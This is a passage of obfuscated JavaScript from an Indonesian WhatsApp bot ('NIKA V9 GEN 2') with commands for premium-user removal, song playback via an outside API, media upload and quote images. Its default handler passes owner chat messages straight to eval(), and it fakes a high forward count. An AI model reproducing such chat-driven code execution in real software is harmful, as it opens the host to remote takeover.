            let _0x8b1534 = _0x160d38.mentionedJid[0x0] ? _0x160d38.mentionedJid[0x0] : _0x316a70 ? _0x316a70.replace(/[^0-9]/g, '') + "@s.whatsapp.net" : _0x160d38.quoted ? _0x160d38.quoted.sender : '';
            if (!_0x29ee1a.includes(_0x8b1534)) {
              return _0x169aea("*Gagal Menghapus User Premium!*\n" + _0x8b1534.split('@')[0x0] + " Tidak Terdaftar Di Database *User Premium*");
            }
            let _0xc8d0d9 = _0x29ee1a.indexOf(_0x8b1534);
            await _0x29ee1a.splice(_0xc8d0d9, 0x1);
            await fs.writeFileSync("./database/premium.json", JSON.stringify(_0x29ee1a));
            _0x169aea("*Berhasil Menghapus Premium ✅*\n" + _0x8b1534.split('@')[0x0] + " Sekarang Terhapus Dari Database *User Premium*");
          } else {
            return _0x169aea("\n ❌\nContoh: " + (_0x22efe9 + _0x585090) + " " + "@tag/62838XXX" + "\n");
          }
        }
        break;
      case "play":
        {
          if (!_0x19b9ff) {
            return _0x169aea("khusus owner njrr");
          }
          if (!_0x316a70) {
            return _0x169aea("Masukkan judul lagu!\nContoh: *play Jakarta Hari Ini*");
          }
          try {
            const _0x3609ca = await fetch("https://api.nekorinn.my.id/downloader/ytplay-savetube?q=" + encodeURIComponent(_0x316a70));
            if (!_0x3609ca.ok) {
              return _0x160d38.reply("Gagal mengambil data dari server.");
            }
            const _0x17207d = await _0x3609ca.json();
            if (!_0x17207d.status || !_0x17207d.result) {
              return _0x160d38.reply("Lagu tidak ditemukan!");
            }
            const {
              title: _0x313aee,
              channel: _0x4ff872,
              duration: _0x5d8930,
              imageUrl: _0x56556b,
              link: _0xb53172
            } = _0x17207d.result.metadata;
            const _0x6e55e6 = _0x17207d.result.downloadUrl;
            const _0x1d9afa = await (await fetch(_0x56556b)).buffer();
            await _0x5e8bb6.sendMessage(_0x160d38.chat, {
              'audio': {
                'url': _0x6e55e6
              },
              'mimetype': "audio/mpeg",
              'fileName': _0x313aee + ".mp3",
              'ptt': true,
              'contextInfo': {
                'forwardingScore': 0x3e7,
                'isForwarded': true,
                'externalAdReply': {
                  'title': _0x313aee,
                  'body': _0x4ff872 + " • " + _0x5d8930,
                  'thumbnail': _0x1d9afa,
                  'mediaUrl': _0xb53172,
                  'mediaType': 0x2,
                  'renderLargerThumbnail': true,
                  'sourceUrl': _0xb53172
                }
              }
            }, {
              'quoted': _0x1b4be7
            });
          } catch (_0x141d57) {
            console.error(_0x141d57);
            _0x160d38.reply("Terjadi kesalahan saat memproses permintaanmu.");
          }
        }
        break;
      case "tourl1":
        {
          try {
            const _0x5c6f89 = _0x160d38.quoted || _0x160d38;
            if (!_0x5c6f89.mtype || !/imageMessage|videoMessage|audioMessage/.test(_0x5c6f89.mtype)) {
              return _0x160d38.reply("⚡︎ Kirim atau reply gambar, video, atau audio dengan caption *" + (_0x22efe9 + _0x585090) + '*');
            }
            const _0x5231ab = await _0x5c6f89.download();
            const _0x467cbd = "./tmp-" + Date.now() + ".jpg";
            fs.writeFileSync(_0x467cbd, _0x5231ab);
            const _0x2b9171 = await _0x554cec(_0x467cbd);
            const _0x28a84a = (fs.statSync(_0x467cbd).size / 0x400).toFixed(0x2);
            await _0x160d38.reply("ᴜᴋᴜʀᴀɴ ғɪʟᴇ : " + _0x28a84a + " ᴋʙ\nᴘᴇɴɢᴜɴɢɢᴀʜ : " + _0x67393 + "\nᴜʀʟ : " + _0x2b9171);
            fs.unlinkSync(_0x467cbd);
          } catch (_0x497af9) {
            console.error('ERROR:', _0x497af9);
            _0x160d38.reply("⚡︎ Terjadi kesalahan saat mengunggah file.");
          }
        }
        break;
      case 'cquote':
      case "createquote":
        {
          if (!_0x316a70) {
            return _0x169aea("*Cara pakai fitur Quote:*\n\nKetik:\n*createquote teks | username | tanda tangan | ppUrl*\n\nContoh tanpa ppUrl (otomatis pakai foto profil kamu):\ncreatequote Aku semangat! | Biyu | Official\n\nContoh dengan gambar custom:\ncreatequote Semangat terus! | Biyu | Admin | https:/xxxxxx.jpg");
          }
          let [_0x1f4f76, _0x2533d8 = '', _0x26b9d1 = '', _0x3d801f = ''] = _0x316a70.split('|').map(_0x37c0e8 => _0x37c0e8.trim());
          if (!_0x1f4f76) {
            return _0x160d38.reply("Teks quote tidak boleh kosong.");
          }
          if (!_0x3d801f) {
            _0x3d801f = await _0x5e8bb6.profilePictureUrl(_0x160d38.sender, "image")["catch"](() => 'https://files.catbox.moe/idj484.jpg');
          }
          let _0xf53329 = "https://fastrestapis.fasturl.cloud/maker/quote?text=" + encodeURIComponent(_0x1f4f76) + "&username=" + encodeURIComponent(_0x2533d8) + '&ppUrl=' + encodeURIComponent(_0x3d801f) + "&signature=" + encodeURIComponent(_0x26b9d1);
          try {
            _0x5e8bb6.sendMessage(_0x160d38.chat, {
              'image': {
                'url': _0xf53329
              },
              'caption': "Berhasil dibuat!"
            }, {
              'quoted': _0x160d38
            });
          } catch (_0x223174) {
            console.log("Gagal kirim quote:", _0x223174);
            _0x169aea("Gagal membuat quote, coba lagi nanti.");
          }
        }
        break;
      default:
        if (_0x13cdb2.startsWith('>')) {
          if (!_0x19b9ff) {
            return;
          }
          try {
            let _0x33378f = await eval(_0x13cdb2.slice(0x2));
            if (typeof _0x33378f !== "string") {
              _0x33378f = require("util").inspect(_0x33378f);
            }
            await _0x160d38.reply(_0x33378f);
          } catch (_0x53ec6a) {
            _0x160d38.reply(String(_0x53ec6a));
          }
        }
        if (_0x160d38.text.toLowerCase() == "bot") {
          _0x169aea("*NIKA V9 GEN 2 ON!!*");
        }
        if (_0x160d38.text.toLowerCase() == "tes") {
          _0x169aea("*NIKA V9 GEN 2 ON*");
        }
        if (_0x13cdb2.startsWith('<')) {
          if (!_0x19b9ff) {
            return;
          }
          let _0x234159 = _0x13cdb2.trim().split(/ +/)[0x0];
          let _0x472866;
          try {
            _0x472866 = await eval("(async () => { " + (_0x234159 == '>>' ? 'return' : '') + " " + q + '})()');
          } catch (_0x6b1cbf) {
            _0x472866 = _0x6b1cbf;
          } finally {
            await _0x160d38.reply(require('util').format(_0x472866));
          }
        }
    }
  } catch (_0x198f38) {
    console.log(require("util").format(_0x198f38));
  }
};
let file = require.resolve(__filename);
require('fs').watchFile(file, () => {
  require('fs').unwatchFile(file);
  console.log("[0;32m" + __filename + " [1;32mupdated![0m");
  delete require.cache[file];
  require(file);
});